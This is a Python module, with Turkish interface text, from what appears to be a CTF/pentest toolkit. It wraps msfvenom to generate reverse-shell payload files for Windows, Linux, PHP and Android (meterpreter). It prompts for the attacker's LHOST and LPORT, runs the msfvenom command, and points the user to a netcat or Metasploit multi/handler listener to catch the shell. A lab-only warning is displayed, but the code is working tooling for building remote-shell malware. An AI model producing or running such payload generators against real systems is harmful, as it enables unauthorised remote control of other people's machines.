"""
MSFVENOM Modülü - CTF/lab ortamları için çeşitli formatlarda payload üretir.
"""

import os

from Tools.common import (
    RED,
    RESET,
    YELLOW,
    ask_non_empty,
    ask_optional,
    ask_port,
    clear_output_area,
    print_module_header,
    run_command,
)

OPTIONS = [
    ("1", "Windows exe : windows/x64/shell_reverse_tcp (-f exe)"),
    ("2", "Linux elf   : linux/x64/shell_reverse_tcp (-f elf)"),
    ("3", "PHP         : php/reverse_php (-f raw)"),
    ("4", "Android apk : android/meterpreter/reverse_tcp (-o .apk)"),
]

PAYLOAD_MAP = {
    "1": (
        "windows/x64/shell_reverse_tcp",
        "exe",
        "shell.exe",
        "Şimdi NETCAT kategorisinden Dinleyici seç ve aynı portta dinle.",
    ),
    "2": (
        "linux/x64/shell_reverse_tcp",
        "elf",
        "shell.elf",
        "Şimdi NETCAT kategorisinden Dinleyici seç ve aynı portta dinle.",
    ),
    "3": (
        "php/reverse_php",
        "raw",
        "shell.php",
        "Şimdi NETCAT kategorisinden Dinleyici seç ve aynı portta dinle.",
    ),
    "4": (
        "android/meterpreter/reverse_tcp",
        None,
        "shell.apk",
        "Meterpreter payload üretildi. NETCAT ile yakalanamaz; METASPLOIT içinden 'use exploit/multi/handler' ve 'set payload android/meterpreter/reverse_tcp' ile dinleyin.",
    ),
}


def run() -> None:
    """Msfvenom menüsünü çalıştırır."""
    while True:
        clear_output_area()
        print_module_header(
            category_title="MSFVENOM (Payload Üretici)",
            description="CTF hedefleri için reverse shell payload dosyaları oluşturur.",
            options=OPTIONS,
            warning="Sadece CTF/lab ortamında, izinli hedeflerde kullanın.",
        )

        while True:
            choice = input("Payload Seçimi (ID): ").strip().lower()
            if choice in ("0", "q"):
                return

            if choice in PAYLOAD_MAP:
                payload, fmt, default_out, post_note = PAYLOAD_MAP[choice]
                lhost = ask_non_empty("LHOST (Sizin VPN/tun0 veya yerel IP adresiniz): ")
                lport = ask_port("LPORT (Dinlenecek port, örn: 4444): ")
                out_file = ask_optional(f"Çıktı dosya adı (varsayılan: {default_out}): ") or default_out
                if os.path.exists(out_file):
                    confirm = ask_optional(
                        f"{YELLOW}[!] '{out_file}' zaten mevcut. Üzerine yazılsın mı? (e/H): {RESET}"
                    ).lower()
                    if confirm not in ("e", "evet", "y", "yes"):
                        print(f"{YELLOW}[!] İşlem iptal edildi.{RESET}")
                        continue

                cmd = ["msfvenom", "-p", payload, f"LHOST={lhost}", f"LPORT={lport}"]
                if fmt:
                    cmd.extend(["-f", fmt])
                cmd.extend(["-o", out_file])

                fmt_note = f"-f {fmt}: Çıktı formatı | " if fmt else ""
                notes = (
                    f"-p {payload}: Seçilen payload | LHOST={lhost}: Bağlanılacak IP | "
                    f"LPORT={lport}: Bağlanılacak port | {fmt_note}-o {out_file}: Çıktı dosyası."
                )
                run_command(
                    cmd,
                    param_notes=notes,
                    post_note=post_note,
                )
                break

            print(f"{RED}[!] Geçersiz ID{RESET}")
